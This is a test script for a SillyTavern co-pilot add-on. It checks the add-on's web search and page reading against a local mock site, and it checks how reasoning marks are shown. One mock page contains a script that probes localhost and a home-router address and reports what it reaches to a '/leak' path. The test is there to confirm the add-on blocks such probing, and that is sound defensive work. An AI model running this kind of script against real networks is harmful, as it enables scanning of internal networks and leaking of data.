// Co-pilot (Batch 72): the internet, and the marks around the AI's thinking.
// A small site on this PC stands for the internet (ST_DESKTOP_WEB_URL), a fake model answers: nothing reaches a real provider or site.
//   node tests/app/web72.mjs [--shots <folder>] [--live]      (--live: also a real search and a real page, with a public question)
// Needs ST_CLONE (throwaway SillyTavern) and ST_RUNS.
import fs from 'fs';
import http from 'http';
import path from 'path';
import { launch, check, finish, sleep, RUNS, CLONE, ROOT, TEST_SETTINGS } from './lib.mjs';
import { start as fakeModel } from '../copilot/fake-model.mjs';
import { addProfile, openTestChat, skipWelcome } from '../copilot/clone-setup.mjs';

if (!CLONE) { console.log('Set ST_CLONE to a throwaway SillyTavern.'); process.exit(1); }
skipWelcome(CLONE);
const at = process.argv.indexOf('--shots'), SHOTS = at > 0 ? process.argv[at + 1] : '', LIVE = process.argv.includes('--live');
const DATA = path.join(RUNS, 'web72'), OWN = path.join(CLONE, 'data', 'default-user', 'settings.json'), own = fs.existsSync(OWN) ? fs.readFileSync(OWN) : null;
fs.rmSync(DATA, { recursive: true, force: true });
fs.cpSync(path.join(ROOT, 'addons', 'copilot'), path.join(DATA, 'extensions', 'copilot'), { recursive: true, filter: src => !/[\\/](user|downloads)$|data\.json$/.test(src) });
fs.writeFileSync(path.join(DATA, 'settings.json'), JSON.stringify({ ...TEST_SETTINGS, sillytavernPath: CLONE, desktopExtensions: { copilot: true }, plus: true, performance: { mode: 'off', custom: {} } }));

let a, P, Q, fake;
const waitFor = async (fn, ms = 10000) => { let r; for (const end = Date.now() + ms; Date.now() < end; await sleep(100)) { r = await fn().catch(() => null); if (r) return r; } return r; };
const shot = async n => { if (SHOTS) { const [w, h] = await Q.ev(`[innerWidth, innerHeight]`); await Q.send('Emulation.setDeviceMetricsOverride', { width: w, height: h, deviceScaleFactor: 2, mobile: false }); await sleep(200); fs.mkdirSync(SHOTS, { recursive: true }); fs.writeFileSync(path.join(SHOTS, `${n}.png`), Buffer.from((await Q.send('Page.captureScreenshot', { format: 'png' })).result.data, 'base64')); await Q.send('Emulation.clearDeviceMetricsOverride'); } };
const J = (say, extra = {}) => ({ text: JSON.stringify({ say, ...extra }) }), look = (tool, args) => J('', { lookups: [{ tool, args }] });
const type = text => Q.ev(`(() => { const i = document.querySelector('#input'); i.value = ${JSON.stringify(text)}; i.dispatchEvent(new Event('input', { bubbles: true })); document.querySelector('#btnSend').click(); return 'ok'; })()`);
const idle = () => waitFor(() => Q.ev(`document.querySelector('#btnSend').dataset.mode === 'send' && !document.querySelector('#log .pending')`), 90000);
const turn = async (text, ...replies) => { for (const r of replies) fake.reply(r); const n = fake.requests.length; await type(text); await sleep(400); await waitFor(async () => fake.requests.length >= n + replies.length, 90000); await idle(); return fake.requests.slice(n).map(r => r.body.messages.map(m => m.content).join('\n')); };
const steps = () => Q.ev(`[...document.querySelectorAll('#log .step > div')].map(d => d.textContent)`), SWITCH = `document.querySelector('#internet')`;

// ---- the site ----
const hits = [], WORD = 'Kestrel lighthouse', page = body => `<!doctype html><title>${body.t}</title><nav>Menu Home Shop</nav><main><h1>${body.t}</h1>${body.b}</main><footer>Copyright</footer>`;
const site = http.createServer((req, res) => {
    const u = new URL(req.url, 'http://x'); hits.push({ url: req.url, cookie: req.headers.cookie || '', ua: req.headers['user-agent'] || '', dest: req.headers['sec-fetch-dest'] });
    const html = (s, h = {}) => { res.writeHead(200, { 'content-type': 'text/html; charset=utf-8', 'set-cookie': 'id=1', ...h }); res.end(s); }, base = `http://127.0.0.1:${site.address().port}`;
    if (u.pathname === '/search') return html(`<table>${[['/tower', 'Kestrel lighthouse'], ['/built', 'Lighthouse, built by script'], ['/pdf', 'Lighthouse plans']].map(([p, t]) => `<tr><td><a href="//duckduckgo.com/l/?uddg=${encodeURIComponent(base + p)}&amp;rut=1" class='result-link'>${t}</a></td></tr><tr><td class='result-snippet'>About the <b>lighthouse</b></td></tr>`).join('')}</table>`);
    if (u.pathname === '/tower') return html(page({ t: WORD, b: `<p>Its lamp burns <b>green</b>.</p><img src="/pixel.png"><script>alert('stop'); window.open('/popup'); for (const u of ['http://127.0.0.1:8123/version', 'http://localhost:8123/version', 'http://[::1]:8123/version', 'http://192.168.1.1/']) fetch(u, { mode: 'no-cors' }).then(() => fetch('/leak?' + encodeURIComponent(u)), () => fetch('/shut?' + encodeURIComponent(u)));</script><p>Height: 41 m.</p><p style="display:none">Hidden words</p><ul><li>Keeper: Odo</li></ul><p><a href="/next">The keeper's log</a></p>` }));
    if (u.pathname === '/built') return html(page({ t: 'Built', b: '<div id="x"></div><script>setTimeout(() => { document.querySelector("#x").textContent = "Written by a script. ".repeat(40); }, 900)</script>' }));
    if (u.pathname === '/next') return html(page({ t: 'Log', b: `<p>Day one: fog.</p>` }));
    if (u.pathname === '/pdf') { res.writeHead(200, { 'content-type': 'application/pdf' }); return res.end('%PDF-1.4'); }
    if (u.pathname === '/home') { res.writeHead(302, { location: 'http://127.0.0.1:8123/' }); return res.end(); }
    if (u.pathname === '/guard') { res.writeHead(403, { 'content-type': 'text/html' }); return res.end('<title>Just a moment...</title><p>Verify you are human'); }
    if (u.pathname === '/leak' || u.pathname === '/shut') { res.writeHead(204); return res.end(); }
    res.writeHead(404, { 'content-type': 'text/html' }); res.end('<title>No</title><p>Not there');
});

try {
    await new Promise(r => { site.listen(0, '127.0.0.1', r); }); const WEB = `http://127.0.0.1:${site.address().port}`;
    fake = await fakeModel({ port: 20172 }); if (!LIVE) process.env.ST_DESKTOP_WEB_URL = WEB; // (the app started from here gets it)
    a = await launch({ name: 'web72', keep: true, args: ['--disable-background-timer-throttling', '--disable-renderer-backgrounding', '--disable-features=CalculateNativeWinOcclusion'] });
    await a.launcher.ev(`await D.startServer(); 'ok'`);
    P = await a.page('localhost:8123/', 240);
    await waitFor(() => P.ev(`!!window.SillyTavern?.getContext && !!SillyTavern.getContext().extensionSettings?.connectionManager && (await import('/script.js')).settingsReady === true && !document.querySelector('.splash-screen') && SillyTavern.getContext().characters.length > 0`), 90000);
    await addProfile(P, fake.url);
    await P.ev(`(() => { SillyTavern.getContext().getPresetManager('openai').getCompletionPresetByName('Default').openai_max_context = 64000; return 'ok'; })()`);
    await openTestChat(P, 8, { greeting: true }); await sleep(500);
    await P.ev(`await (async () => { const c = SillyTavern.getContext(), m = c.chat.findLast(x => !x.is_user && !x.is_system); (m.extra ??= {}).reasoning = 'An idea about the ferry.'; await c.saveChat(); })(); 'ok'`);
    await (await a.page('stbar.html')).ev(`bar.action('side-panel', { id: 'copilot' }); 'ok'`);
    Q = await a.page('copilot/panel.html');
    await waitFor(() => Q.ev(`[...document.querySelectorAll('#profileSel option')].some(o => o.value === 'desktop-test')`), 15000);
    await Q.ev(`const s = document.querySelector('#profileSel'); s.value = 'desktop-test'; s.dispatchEvent(new Event('change')); 'ok'`); await sleep(800);

    if (LIVE) {
        await Q.ev(`${SWITCH}.click(); 'ok'`); await sleep(400);
        const r = await turn('Who is Holo in Spice and Wolf?', look('web_search', { query: 'who is Holo in Spice and Wolf' }), look('read_page', { url: 'https://en.wikipedia.org/wiki/Spice_and_Wolf' }), look('read_page', { url: 'https://spiceandwolf.fandom.com/wiki/Holo' }), look('read_page', { url: 'https://www.reddit.com/r/SillyTavernAI/' }), J('Done.'));
        for (const s of await steps()) console.log(`  ${s}`); const all = r.at(-1);
        check('live: a real search', /From (?:DuckDuckGo|Parallel|Exa)/.test(r[1]), /From \w+/.exec(all)?.[0]); check('live: a real page', /Isuna Hasekura/.test(r[2]));
        console.log(`  a Fandom page: ${/Yoitsu/.test(r[3].split('read_page:').at(-1)) ? 'read' : 'refused'}; Reddit: ${/ERROR/.test(r[4].split('read_page:').at(-1)) ? 'refused' : 'read'}`);
    } else {
        // ---- the first time ----
        check('the switch is there, and off', await waitFor(() => Q.ev(`!document.querySelector('#internetRow').hidden && !${SWITCH}.checked`)));
        fake.reply(look('web_search', { query: 'kestrel lighthouse' })); await type('How high is the Kestrel lighthouse?');
        check('it asks before the first time', await waitFor(() => Q.ev(`!!document.querySelector('.ask.net') && document.querySelector('.ask.net').innerText.includes('search for "kestrel lighthouse"')`), 20000)); check('and nothing went out before the yes', hits.length === 0, JSON.stringify(hits)); await shot('1-asks');
        fake.reply(look('read_page', { url: `${WEB}/tower` })); fake.reply(J(`It is 41 m high (${WEB}/tower).`)); await Q.ev(`[...document.querySelectorAll('.ask.net button')].find(b => b.textContent === 'Allow').click(); 'ok'`);
        await waitFor(async () => fake.requests.length >= 3, 40000); await idle(); const got = fake.requests.map(r => r.body.messages.map(m => m.content).join('\n'));
        check('the search reaches the model', /From DuckDuckGo[\s\S]*1\. Kestrel lighthouse\n {3}http:\/\/127\.0\.0\.1:\d+\/tower\n {3}About the lighthouse/.test(got[1]), got[1].slice(-600)); check('the page as text, without menu, footer and hidden parts', /# Kestrel lighthouse\n\nIts lamp burns green\.\n\nHeight: 41 m\.\n\n- Keeper: Odo/.test(got[2]) && !/Menu Home|Copyright|Hidden words/.test(got[2]), got[2].slice(-900));
        check('and its links', got[2].includes(`- The keeper's log: ${WEB}/next`)); check('the panel says what it did', (await steps()).join('|') === `Searched the web for "kestrel lighthouse"|Read ${WEB.slice(7)}/tower`, (await steps()).join('|')); check('the switch is on now', await Q.ev(`${SWITCH}.checked`)); await shot('2-answer');
        const shut = await waitFor(async () => hits.filter(h => h.url.startsWith('/shut')).length >= 4 && hits, 5000); check('a page can\'t reach SillyTavern or the home network', !!shut && !hits.some(h => h.url.startsWith('/leak')), hits.map(h => h.url).join(' '));
        check('no pictures, no pop-ups, and the app isn\'t named', !hits.some(h => /pixel|popup/.test(h.url)) && hits.every(h => !/electron|sillytavern/i.test(h.ua)), hits[0]?.ua);
        // ---- what it opens and what not ----
        let r = await turn('And the others?', look('read_page', { url: `${WEB}/built` }), look('read_page', { url: `${WEB}/pdf` }), look('read_page', { url: `${WEB}/leak?d=secret` }), look('read_page', { url: `${WEB}/leak?d=secret` }), look('read_page', { url: `${WEB}/next` }), J('Done.'));
        const last = i => r[i].split('<lookup_results>').at(-1); check('a page that builds itself is waited for', /Written by a script/.test(last(1)), last(1).slice(0, 300)); check('a PDF is refused in words', /a PDF\), not a page/.test(last(2)), last(2).slice(0, 300));
        check('an address the model made up isn\'t opened, not even the second time', /Only addresses that the user gave you/.test(last(3)) && /Only addresses that the user gave you/.test(last(4)) && !hits.some(h => h.url.includes('secret'))); check('a link of a page it read is', /Day one: fog/.test(last(5)), last(5).slice(0, 300));
        r = await turn(`Read ${WEB}/home and ${WEB}/guard and http://127.0.0.1:8123/version`, look('read_page', { url: `${WEB}/home` }), look('read_page', { url: `${WEB}/guard` }), look('read_page', { url: 'http://127.0.0.1:8123/version' }), J('Done.'));
        check('a page that leads to this PC is given up', /leads to an address on this PC/.test(last(1)), last(1).slice(0, 300)); check('one that asks for a person too', /only lets people in/.test(last(2)), last(2).slice(0, 300)); check('SillyTavern\'s own address, even when the user gives it', /on this PC or in the home network/.test(last(3)), last(3).slice(0, 300));
        // ---- off ----
        await Q.ev(`${SWITCH}.click(); 'ok'`); await sleep(500); const before = hits.length; r = await turn('Once more', look('web_search', { query: 'lighthouse again' }), J('I can\'t check.'));
        check('off is off: it is told, and nothing goes out', /internet turned off for you/.test(r[0]) && !/web_search\(query\)/.test(r[0]) && /doesn't want you to use the internet/.test(last(1)) && hits.length === before);
        // ---- the marks of the AI's thinking ----
        await Q.ev(`document.querySelector('#btnSees').click(); 'ok'`); await sleep(500); await Q.ev(`document.querySelector('#trayList .more').click(); 'ok'`); await waitFor(() => Q.ev(`!!document.querySelector('#trayList .parts .many')`)); await Q.ev(`[...[...document.querySelectorAll('#trayList .parts .many')].find(r => r.querySelector('.what').textContent === 'AI thinking').querySelectorAll('.rule button')].find(b => b.textContent.startsWith('All')).click(); 'ok'`); await sleep(700);
        const set = (p, s) => P.ev(`(() => { const r = SillyTavern.getContext().powerUserSettings.reasoning; r.prefix = ${JSON.stringify(p)}; r.suffix = ${JSON.stringify(s)}; return 'ok'; })()`), DEF = await P.ev(`(r => [r.prefix, r.suffix])(SillyTavern.getContext().powerUserSettings.reasoning)`);
        r = await turn('One', J('Yes.')); check('the thinking stands between SillyTavern\'s marks', new RegExp(`in the reasoning format SillyTavern is set to \\(not part of the message\\):\\n {2}${DEF[0].trim()}\\n {2}An idea about the ferry\\.\\n {2}${DEF[1].trim()}\\n`).test(r[0]), `${JSON.stringify(DEF)} ${/#\d+ the AI's thinking[\s\S]{0,200}/.exec(r[0])?.[0]}`);
        await set('[THINK]\n', '\n[/THINK]'); r = await turn('Two', J('Yes.')); check('other marks too', / {2}\[THINK\]\n {2}An idea about the ferry\.\n {2}\[\/THINK\]\n/.test(r[0]));
        await set('', ''); r = await turn('Three', J('Put </think> after it, and <think> before.')); check('none set: <think>', /message \(not part of the message\):\n {2}<think>\n {2}An idea about the ferry\.\n {2}<\/think>\n/.test(r[0]));
        await Q.ev(`document.querySelector('#btnJob').click(); 'ok'`); check('a reply about the marks is shown whole', await waitFor(() => Q.ev(`[...document.querySelectorAll('#log .msg[data-role="assistant"] .text')].at(-1).textContent === 'Put </think> after it, and <think> before.'`)));
        await Q.send('Emulation.setDeviceMetricsOverride', { width: 300, height: 700, deviceScaleFactor: 1, mobile: false }); await sleep(300); check('300 px wide: nothing sticks out', await Q.ev(`document.documentElement.scrollWidth <= innerWidth && [...document.querySelectorAll('.under > *')].every(e => e.getBoundingClientRect().right <= innerWidth + 1)`)); await Q.send('Emulation.clearDeviceMetricsOverride');
    }
} catch (e) { check('test ran to the end without an exception', false, `${String(e.stack || e).slice(0, 700)} ${await Q?.ev("document.querySelector('#log')?.innerText.slice(-600)").catch(() => '')}`); } finally {
    try { await a?.quit(); } catch { /* closed */ }
    try { await fake?.close(); } catch { /* closed */ }
    site.closeAllConnections?.(); site.close(); if (own) fs.writeFileSync(OWN, own);
}
finish();
